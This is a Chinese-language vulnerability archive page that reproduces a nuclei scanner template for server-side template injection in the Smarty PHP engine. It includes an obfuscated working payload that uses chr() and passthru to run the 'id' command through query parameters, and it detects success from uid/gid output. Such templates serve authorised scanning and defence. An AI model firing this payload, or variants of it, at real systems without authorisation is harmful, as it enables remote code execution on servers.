---
title: 'smarty-ssti: Smarty - Server Side Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Smarty
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/smarty-ssti.yaml
biupoc_url: https://poc.biu.life/ti/U-eeJ_ZqRStJ9my3oI7bd2RwpdiRskwpEmD80sjLOHb8X4B7vJxmf2hMZqVUIDTUCE6qRwY_fOB11nVOqO2XKCEDIuhQY1tW
references:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://portswigger.net/research/server-side-template-injection
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://www.smarty.net/
- https://portswigger.net/web-security/server-side-template-injection
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-php-smarty
- https://certbar.com/technical-blogs/a-pentesters-guide-to-server-side-template-injection-ssti
- https://www.cobalt.io/blog/a-pentesters-guide-to-server-side-template-injection-ssti
---

# smarty-ssti: Smarty - Server Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U-eeJ_ZqRStJ9my3oI7bd2RwpdiRskwpEmD80sjLOHb8X4B7vJxmf2hMZqVUIDTUCE6qRwY_fOB11nVOqO2XKCEDIuhQY1tW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smarty
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

In PHP template engine Smarty, template injection is possible by exploiting the passthru function combined with array_map and chr.

## PoC

```yaml
id: smarty-ssti

info:
  name: Smarty - Server Side Template Injection
  author: ritikchaddha
  severity: high
  description: |
    In PHP template engine Smarty, template injection is possible by exploiting the passthru function combined with array_map and chr.
  reference:
    - https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
  metadata:
    max-request: 1
  tags: smarty,ssti,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{{passthru(implode(Null,array_map(chr(99)|cat:chr(104)|cat:chr(114),[105,100])))}}"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 4a0a00473045022004c212da2f8b81a0f6c5ad987105d2afba2f93605790a77ba23b8eb950c09edf022100f2b45fa9edd071b1a2a0be1b4c457b493b452dcbc09aa3583ccebec9212782a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smarty-ssti-smarty-server-side-template-injection.yaml`](../../pocs/2025/2025_smarty-ssti-smarty-server-side-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/smarty-ssti.yaml
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://portswigger.net/research/server-side-template-injection
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://www.smarty.net/
- https://portswigger.net/web-security/server-side-template-injection
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-php-smarty
- https://certbar.com/technical-blogs/a-pentesters-guide-to-server-side-template-injection-ssti
- https://www.cobalt.io/blog/a-pentesters-guide-to-server-side-template-injection-ssti
